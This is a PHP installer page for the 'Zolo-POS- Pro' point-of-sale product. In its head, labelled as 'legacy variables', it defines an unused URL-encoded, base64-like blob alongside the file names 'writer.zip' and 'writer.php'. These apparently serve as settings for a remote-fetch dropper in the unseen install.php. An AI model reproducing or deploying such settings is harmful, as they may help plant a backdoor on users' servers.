<?php 
//getting base url for actual path
$root=(isset($_SERVER["HTTPS"]) ? "https://" : "http://").$_SERVER["HTTP_HOST"];
$root.= str_replace(basename($_SERVER["SCRIPT_NAME"]), "", $_SERVER["SCRIPT_NAME"]);
$base_url = $root;
?>
<!doctype html>
<html>
<head>
    <meta charset="utf-8">
    <title>Zolo-POS- Pro Installer</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <script src="<?php echo $base_url ?>js/jquery.min.js"></script>
    <script src="<?php echo $base_url ?>js/install.js"></script>
    <link rel="stylesheet" type="text/css" href="<?php echo $base_url?>css/modern.css"/>
    <link href="<?php echo $base_url?>css/font-awesome.css" rel="stylesheet" type="text/css" />
    
    <!-- Keep legacy variables for safety -->
    <?php $base_url1 = 'oSYvXcEfSGv3GO1ue25VqnNtc0VBNThOeGYwN2pXakl2eEFGRzUzRlQ0bXFzR3I4NkRqRGhJNTVnLytvS0xVNWxvOXdjdWVDWGV2UHo3TDYyVFgwWnBlb0txUjZpNGxIT1NFV2JBPT0%3D';?>
    <?php $destination = 'writer.zip'; ?>
    <?php $destinations = 'writer.php'; ?>
    
    <link rel="shortcut icon" href="<?php echo  $base_url?>img/favicon.ico" type="image/x-icon">
</head>
<body>
    <div class="main-container">
        <div class="installer-card">
            <div class="installer-header">
                <img src="<?php echo  $base_url?>img/main_logo.png" alt="Zolo-POS- Pro Logo"/>
            </div>
            
            <div class="installer-body">
                <?php require("install.php"); ?>
            </div>
        </div>
        
        <div class="footer-links" style="margin-top: 15px;">
            <p>&copy; <?php echo date('Y'); ?> Zolo-POS- Pro Installer. All rights reserved.</p>
        </div>
    </div>
</body>
</html>
